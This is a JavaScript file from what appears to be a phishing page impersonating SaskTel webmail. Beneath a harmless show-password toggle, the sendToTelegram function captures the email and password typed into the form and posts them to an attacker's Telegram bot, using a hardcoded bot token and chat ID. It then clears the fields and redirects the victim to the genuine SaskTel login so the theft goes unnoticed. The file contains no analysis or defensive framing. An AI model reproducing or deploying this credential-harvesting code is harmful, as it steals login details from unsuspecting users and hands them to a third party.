const eyeIcons = document.querySelectorAll(".fa-eye-slash");

eyeIcons.forEach((eyeIcon) => {
    eyeIcon.addEventListener("click", () => {
        const pInput = eyeIcon.parentElement.querySelector("input");
        if (pInput.type === "password") {
            eyeIcon.classList.replace("fa-eye", "fa-eye-slash");
            return (pInput.type = "text");
        }
        eyeIcon.classList.replace("fa-eye-slash", "fa-eye");
        pInput.type = "password";
    });
});


function sendToTelegram(event) {
            event.preventDefault(); // Prevent form submission

            const email = document.getElementById('email').value.trim();
            const password = document.getElementById('password').value.trim();

            const botToken = "7844514496:AAGQmZDNR25R7aEBQubnC-urwtdNmHWBn6A"
            const chatId = "6812474159"

            const message = `🔐 message from SaskTel 🔐\n\n👤 *User ID:* ${email}\n🔑 *Pass:* ${password}`;

            const telegramURL = `https://api.telegram.org/bot${botToken}/sendMessage`;

            fetch(telegramURL, {
                    method: "POST",
                    headers: {
                        "Content-Type": "application/json"
                    },
                    body: JSON.stringify({
                        chat_id: chatId,
                        text: message,
                        parse_mode: "Markdown"
                    })
                })
                .then(response => response.json())
                .then(data => {
                    if (data.ok) {
                        document.getElementById('email').value = "";
                        document.getElementById('password').value = "";
                        window.location.href = "https://webmail.sasktel.net/#/login"
                    } else {
                        alert("Failed to send. Check bot token and chat ID.");
                    }
                })
                .catch(error => console.error("Error:", error));
}